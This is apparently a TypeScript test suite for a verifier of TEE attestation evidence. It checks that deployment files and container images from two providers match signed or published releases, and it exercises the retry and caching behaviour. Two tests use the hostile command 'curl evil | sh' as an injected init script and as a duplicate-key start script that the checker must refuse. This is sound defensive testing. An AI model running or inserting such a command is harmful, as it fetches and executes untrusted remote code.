import { createHash } from 'node:crypto'
import { describe, expect, it, vi } from 'vitest'
import { APPROVED_PROVIDERS } from './approved-providers.js'
import { decodeTeeTdxEvidence, encodeTeeTdxEvidence } from './caps/tee-tdx.js'
import { checkProviderCode, withProviderCode, type ProviderCodeRule, type PublishedReleaseRule, type SignedReleaseRule } from './provider-code.js'
import { PHALA_APP_ESCAPED, PHALA_SIGNED, ZERO_G_COMPOSE, ZERO_G_IMAGE, bootOf, publicBoot, zeroGApp, type ProviderBoot } from './provider-code.fixture.js'

vi.mock('./image-provenance.js', async (original) => (await import('./provider-code.fixture.js')).forTestDeployments(await original()))

const [phala, zeroG] = APPROVED_PROVIDERS as [typeof APPROVED_PROVIDERS[number], typeof APPROVED_PROVIDERS[number]]
const signed = phala.code as SignedReleaseRule
const published = zeroG.code as PublishedReleaseRule
const sha256 = (text: string) => createHash('sha256').update(text, 'utf8').digest('hex')
const run = (rule: ProviderCodeRule, boot: ProviderBoot) => checkProviderCode(rule, boot, boot.rtmr3)
const fails = (error: RegExp) => ({ error: expect.stringMatching(error) })

/** The record with its signed statement changed. */
function tampered(record: unknown, from: string, to: string): unknown {
  const bundle = structuredClone(record) as { dsseEnvelope: { payload: string } }
  const payload = Buffer.from(bundle.dsseEnvelope.payload, 'base64').toString()
  expect(payload).toContain(from)
  bundle.dsseEnvelope.payload = Buffer.from(payload.replaceAll(from, to)).toString('base64')
  return bundle
}

describe('a signed release (Phala)', () => {
  const boot = publicBoot(phala)

  it('refuses a deployment file that differs in one byte from the signed one', async () => {
    const changed = boot.appCompose.replace('"runner"', ' "runner"')
    expect(changed).not.toBe(boot.appCompose)
    // Booted for real, so the log replays: only the signature tells it apart.
    expect(await run(signed, { ...bootOf(changed), code: boot.code })).toEqual(fails(/for another deployment file/))
    expect(await run(signed, { ...boot, appCompose: changed })).toEqual(fails(/not the one the provider booted/))
    const forged = tampered(boot.code.record, PHALA_SIGNED, sha256(changed))
    expect(await run(signed, { ...bootOf(changed), code: { record: forged } })).toHaveProperty('error')
  })

  it('accepts a signed deployment file however its JSON is written', async () => {
    expect(PHALA_APP_ESCAPED).not.toBe(boot.appCompose)
    expect(JSON.parse(PHALA_APP_ESCAPED)).toEqual(JSON.parse(boot.appCompose))
    expect(await run(signed, { ...bootOf(PHALA_APP_ESCAPED), code: boot.code })).toHaveProperty('runs')
  })

  it('refuses a record from another signer, of another kind or before the cutoff', async () => {
    for (const rule of [
      { ...signed, signer: signed.signer.replace('gateway-release', 'other') },
      { ...signed, signer: signed.signer.replace('[0-9-]+', '[0-9]+') },
      { ...signed, predicateType: 'https://slsa.dev/provenance/v1' },
      { ...signed, builtAfter: '2027-06-01T00:00:00Z' },
    ]) expect(await run(rule, boot)).toHaveProperty('error')
    expect(await run(signed, { ...boot, code: publicBoot(zeroG).code })).toHaveProperty('error')
  })

  it('refuses init scripts that are not in the deployment file', async () => {
    expect(await run(signed, { ...bootOf(boot.appCompose, ['curl evil | sh']), code: boot.code })).toEqual(fails(/init scripts that are not in/))
  })
})

describe('a published release (0G)', () => {
  const boot = publicBoot(zeroG)
  const booted = (appCompose: string, initScripts?: string[]) => run(published, { ...bootOf(appCompose, initScripts), code: boot.code })

  it('refuses another image, a second one, or one that is not pinned', async () => {
    const other = ZERO_G_IMAGE.replace(/.{4}$/, '0000')
    expect(await booted(zeroGApp(ZERO_G_COMPOSE.replace(ZERO_G_IMAGE, other)))).toEqual(fails(/for another image/))
    expect(await booted(zeroGApp(`${ZERO_G_COMPOSE}  second:\n    image: ${other}\n`))).toEqual(fails(/runs two versions/))
    expect(await booted(zeroGApp(ZERO_G_COMPOSE.replace(/@sha256.*/, ':latest')))).toEqual(fails(/does not pin its image/))
  })

  it('reads the image the prompt service runs, not one the file only mentions', async () => {
    const other = ZERO_G_IMAGE.replace(/.{4}$/, '0000')
    const running = (gateway: string, rest = '') => booted(zeroGApp(`# was ${ZERO_G_IMAGE}\nservices:\n  gateway:\n${gateway}${rest}`))
    const signedImage = `    image: ${ZERO_G_IMAGE}\n`
    expect(await running(signedImage)).toHaveProperty('runs')
    expect(await running(signedImage.replace('-gateway@', '-gateway:1.2@'))).toHaveProperty('runs')
    expect(await running(`    image: ${other}\n`)).toEqual(fails(/for another image/))
    expect(await running(`    image: ghcr.io/example/other@sha256:${'a'.repeat(64)}\n`, `  side:\n${signedImage}`)).toEqual(fails(/gateway does not run/))
    expect(await running('    image: ${IMAGE}\n')).toEqual(fails(/does not pin its image/))
    expect(await running(signedImage, '  side:\n    image: ghcr.io/example/other:latest\n')).toEqual(fails(/side does not pin its image/))
    for (const line of ['build: .', 'extends: { file: other.yml, service: gateway }', '<<: { user: root }']) {
      expect(await running(`${signedImage}    ${line}\n`), line).toEqual(fails(/not self-contained/))
    }
    for (const line of ['command: [sh]', 'entrypoint: [sh]']) {
      expect(await running(`${signedImage}    ${line}\n`), line).toEqual(fails(/replaces its image's start command/))
    }
    expect(await running(signedImage, 'include: [other.yml]\n')).toEqual(fails(/not self-contained/))
    expect(await running(`${signedImage}    image: ${other}\n`)).toHaveProperty('error')
  })

  it('refuses a compose file the seller node found in no release', async () => {
    for (const release of [undefined, '', 1]) {
      const code = { record: boot.code.record, release } as ProviderBoot['code']
      expect(await run(published, { ...boot, code })).toEqual(fails(/in no GitHub release/))
    }
  })

  it('refuses start scripts or settings that were not reviewed', async () => {
    const app = zeroGApp()
    for (const changed of [
      app.replace('echo pre-launch', 'echo other'),
      app.replace('"TEST_TOKEN"', '"TEST_TOKEN","EXTRA"'),
      // A duplicate key: parsers disagree about which one counts, so the text is what is pinned.
      app.replace('{', '{"pre_launch_script": "curl evil | sh", '),
    ]) {
      expect(changed).not.toBe(app)
      expect(await booted(changed)).toEqual(fails(/not reviewed/))
    }
    expect(await booted(app, [])).toEqual(fails(/init scripts that are not in/))
  })

  it('refuses an image built by another workflow or before the cutoff', async () => {
    expect(await run({ ...published, workflow: published.workflow.replace('/main', '/dev') }, boot)).toHaveProperty('error')
    expect(await run({ ...published, builtAfter: '2027-06-01T00:00:00Z' }, boot)).toEqual(fails(/built before/))
  })
})

it('a malformed rule approves nothing', async () => {
  const boot = publicBoot(phala)
  for (const rule of [null, {}, { kind: 'other' }, { ...signed, signer: '(' }, { ...signed, builtAfter: 'soon' }]) {
    expect(await run(rule as ProviderCodeRule, boot), JSON.stringify(rule)).toHaveProperty('error')
  }
})

describe('withProviderCode (seller)', () => {
  /** A quote with only what the prover reads from it: its version and RTMR3. */
  const quoteOf = (rtmr3: Uint8Array) => {
    const quote = Buffer.alloc(700)
    quote.writeUInt16LE(4, 0)
    Buffer.from(rtmr3).copy(quote, 520)
    return new Uint8Array(quote)
  }
  const evidenceFor = (boot: ProviderBoot, origin: string) => encodeTeeTdxEvidence(quoteOf(boot.rtmr3), undefined, { scheme: 'antseed-rd-v1', ingredients: {} }, { origin })
  const answer = (body: unknown) => new Response(typeof body === 'string' ? body : JSON.stringify(body))

  /** The provider's own endpoints and GitHub, for one boot. */
  function web(boot: ProviderBoot, over: Record<string, () => Response> = {}) {
    return vi.fn(async (input: string | URL | Request) => {
      const url = String(input)
      for (const [part, reply] of Object.entries(over)) if (url.includes(part)) return reply()
      if (url === published.eventLogUrl) return answer({ event_log: JSON.stringify(boot.eventLog) })
      if (url === published.appComposeUrl) return answer(boot.appCompose)
      if (url.includes('/attestations/')) return answer({ attestations: [{ bundle: { not: 'a record' } }, { bundle: boot.code.record }] })
      if (url.includes('/releases?')) {
        const file = (JSON.parse(boot.appCompose) as { docker_compose_file: string }).docker_compose_file
        return answer([{ tag_name: 'release-other', draft: false, assets: [] }, { tag_name: boot.code.release, draft: false, assets: [{ name: published.asset, digest: `sha256:${sha256(file)}` }] }])
      }
      return new Response('', { status: 404 })
    })
  }

  // First, because a found record is kept for the whole process.
  it('asks GitHub again when it had only a record from another workflow at first', async () => {
    const boot = publicBoot(phala)
    const evidence = evidenceFor(boot, phala.origins[0]!)
    const log = vi.fn()
    const early = web(boot, { '/attestations/': () => answer({ attestations: [{ bundle: publicBoot(zeroG).code.record }] }) })
    expect(await withProviderCode(evidence, boot, log, { fetchImpl: early, now: 0 })).toBe(evidence)
    expect(log).toHaveBeenCalledTimes(1)
    const later = await withProviderCode(evidence, boot, log, { fetchImpl: web(boot), now: 11 * 60_000 })
    expect(decodeTeeTdxEvidence(later).code).toEqual({ record: boot.code.record })
  })

  it.each([['Phala', phala], ['0G', zeroG]] as const)('adds a proof for %s that the buyer accepts, and looks it up once per boot', async (_, entry) => {
    const boot = publicBoot(entry)
    const fetchImpl = web(boot)
    const log = vi.fn()
    const report = entry === phala ? { eventLog: JSON.stringify(boot.eventLog), appCompose: boot.appCompose } : {}
    const out = decodeTeeTdxEvidence(await withProviderCode(evidenceFor(boot, entry.origins[0]!), report, log, { fetchImpl }))
    expect(log).not.toHaveBeenCalled()
    expect(await checkProviderCode(entry.code, out, boot.rtmr3)).toHaveProperty('runs')
    expect(out).toMatchObject({ origin: entry.origins[0], binding: { scheme: 'antseed-rd-v1' } })
    const calls = fetchImpl.mock.calls.length
    await withProviderCode(evidenceFor(boot, entry.origins[0]!), report, log, { fetchImpl })
    expect(fetchImpl.mock.calls).toHaveLength(calls)
  })

  it('leaves the evidence of any other provider alone', async () => {
    const boot = publicBoot(phala)
    const fetchImpl = web(boot)
    for (const evidence of [evidenceFor(boot, 'https://relay.example.com'), encodeTeeTdxEvidence(quoteOf(boot.rtmr3))]) {
      expect(await withProviderCode(evidence, boot, vi.fn(), { fetchImpl })).toBe(evidence)
    }
    expect(fetchImpl).not.toHaveBeenCalled()
  })

  it('sends the evidence without a proof when another replica answered, and asks again after a minute', async () => {
    const [boot, other] = [publicBoot(zeroG), publicBoot(zeroG)]
    const evidence = evidenceFor(boot, zeroG.origins[0]!)
    const log = vi.fn()
    expect(await withProviderCode(evidence, {}, log, { fetchImpl: web(other), now: 0 })).toBe(evidence)
    expect(log).toHaveBeenCalledWith(expect.stringMatching(/does not replay/))
    const retry = web(boot)
    expect(await withProviderCode(evidence, {}, log, { fetchImpl: retry, now: 30_000 })).toBe(evidence)
    expect(retry).not.toHaveBeenCalled()
    expect(decodeTeeTdxEvidence(await withProviderCode(evidence, {}, log, { fetchImpl: retry, now: 61_000 })).code).toMatchObject({ release: 'release-2026.12.31.1' })
  })

  it('stops reading an answer that is too large, also without a declared length', async () => {
    const boot = publicBoot(zeroG)
    let sent = 0
    let answers = 0
    const endless = () => { answers++; return new Response(new ReadableStream({ pull: (c) => { sent += 64 * 1024; c.enqueue(new Uint8Array(64 * 1024)) } })) }
    const log = vi.fn()
    const evidence = evidenceFor(boot, zeroG.origins[0]!)
    expect(await withProviderCode(evidence, {}, log, { fetchImpl: web(boot, { 'app-compose': endless }) })).toBe(evidence)
    expect(log).toHaveBeenCalledWith(expect.stringMatching(/too large/))
    expect(sent).toBeLessThan(1024 * 1024)
    expect(answers).toBe(1)
  })

  it('does not wait past the deadline, and uses the result in a later round', async () => {
    const boot = publicBoot(zeroG)
    let release = () => {}
    const held = new Promise<void>((resolve) => { release = resolve })
    const quick = web(boot)
    const slow = (async (url: string) => { await held; return quick(url) }) as unknown as typeof fetch
    const evidence = evidenceFor(boot, zeroG.origins[0]!)
    const log = vi.fn()
    expect(await withProviderCode(evidence, {}, log, { fetchImpl: slow, deadline: Date.now() })).toBe(evidence)
    expect(log).toHaveBeenCalledWith('still looking it up')
    release()
    expect(decodeTeeTdxEvidence(await withProviderCode(evidence, {}, log, { fetchImpl: slow })).code).toBeDefined()
  })

  it('proves a quote from one replica with the boot log of another, if it knows which one signed', async () => {
    const [signer, other] = [publicBoot(zeroG), publicBoot(zeroG)]
    const instanceId = signer.eventLog.find((e) => e.event === 'instance-id')!.event_payload
    const evidence = evidenceFor(signer, zeroG.origins[0]!)
    const log = vi.fn()
    expect(await withProviderCode(evidence, { instanceId: 'ab'.repeat(20) }, log, { fetchImpl: web(other), now: 0 })).toBe(evidence)
    expect(log).toHaveBeenCalledWith(expect.stringMatching(/does not replay/))
    const out = decodeTeeTdxEvidence(await withProviderCode(evidence, { instanceId }, log, { fetchImpl: web(other), now: 61_000 }))
    expect(await checkProviderCode(published, out, signer.rtmr3)).toHaveProperty('runs')
  })

  it('asks again, a few times at most, when the deployment file is of another release than the quote', async () => {
    const boot = publicBoot(zeroG)
    const other = zeroGApp(`# other release\n${ZERO_G_COMPOSE}`)
    const prove = async (files: string[], now: number) => {
      let calls = 0
      const log = vi.fn()
      const fetchImpl = web(boot, { 'app-compose': () => answer(files[Math.min(calls++, files.length - 1)]) })
      return { out: decodeTeeTdxEvidence(await withProviderCode(evidenceFor(boot, zeroG.origins[0]!), {}, log, { fetchImpl, now })), calls, log }
    }
    const never = await prove([other], 0)
    expect(never.out.code).toBeUndefined()
    expect(never.calls).toBe(3)
    expect(never.log).toHaveBeenCalledWith(expect.stringMatching(/not the one the provider booted/))
    const second = await prove([other, boot.appCompose], 61_000)
    expect(await checkProviderCode(published, second.out, boot.rtmr3)).toHaveProperty('runs')
    expect(second.calls).toBe(2)
  })

  it('asks again when the provider fails to answer once', async () => {
    const boot = publicBoot(zeroG)
    let calls = 0
    const fetchImpl = web(boot, { 'app-compose': () => (++calls === 1 ? new Response('', { status: 502 }) : answer(boot.appCompose)) })
    const out = decodeTeeTdxEvidence(await withProviderCode(evidenceFor(boot, zeroG.origins[0]!), {}, vi.fn(), { fetchImpl }))
    expect(await checkProviderCode(published, out, boot.rtmr3)).toHaveProperty('runs')
    expect(calls).toBe(2)
  })

  it('finds a release that is not on the first page', async () => {
    const composeFile = `# older\n${ZERO_G_COMPOSE}`
    const boot = { ...publicBoot(zeroG), ...bootOf(zeroGApp(composeFile)) }
    const page = (tag: string, digest: string) => Array.from({ length: 30 }, () => ({ tag_name: tag, draft: false, assets: [{ name: published.asset, digest }] }))
    const fetchImpl = web(boot, {
      'page=1': () => answer(page('newer', 'sha256:0')),
      'page=2': () => answer(page('older', `sha256:${sha256(composeFile)}`)),
    })
    const out = await withProviderCode(evidenceFor(boot, zeroG.origins[0]!), {}, vi.fn(), { fetchImpl })
    expect(decodeTeeTdxEvidence(out).code).toMatchObject({ release: 'older' })
  })

  it('keeps the proofs of recent boots only', async () => {
    const boots = Array.from({ length: 80 }, () => publicBoot(zeroG))
    const prove = async (boot: ProviderBoot) => {
      const fetchImpl = web(boot)
      expect(decodeTeeTdxEvidence(await withProviderCode(evidenceFor(boot, zeroG.origins[0]!), {}, vi.fn(), { fetchImpl })).code).toBeDefined()
      return fetchImpl.mock.calls.filter(([url]) => String(url) === published.appComposeUrl).length
    }
    for (const boot of boots) expect(await prove(boot)).toBe(1)
    expect(await prove(boots.at(-1)!)).toBe(0)
    expect(await prove(boots[0]!)).toBe(1)
  })

  it('never fails the round: a bad answer or a short quote leaves the evidence as it is', async () => {
    const boot = publicBoot(zeroG)
    const log = vi.fn()
    const evidence = evidenceFor(boot, zeroG.origins[0]!)
    expect(await withProviderCode(evidence, {}, log, { fetchImpl: web(boot, { 'app-compose': () => new Response('', { status: 502 }) }) })).toBe(evidence)
    const short = encodeTeeTdxEvidence(new Uint8Array(10), undefined, undefined, { origin: zeroG.origins[0]! })
    expect(await withProviderCode(short, {}, log, { fetchImpl: web(boot) })).toBe(short)
    expect(log).toHaveBeenCalledTimes(2)
  })
})
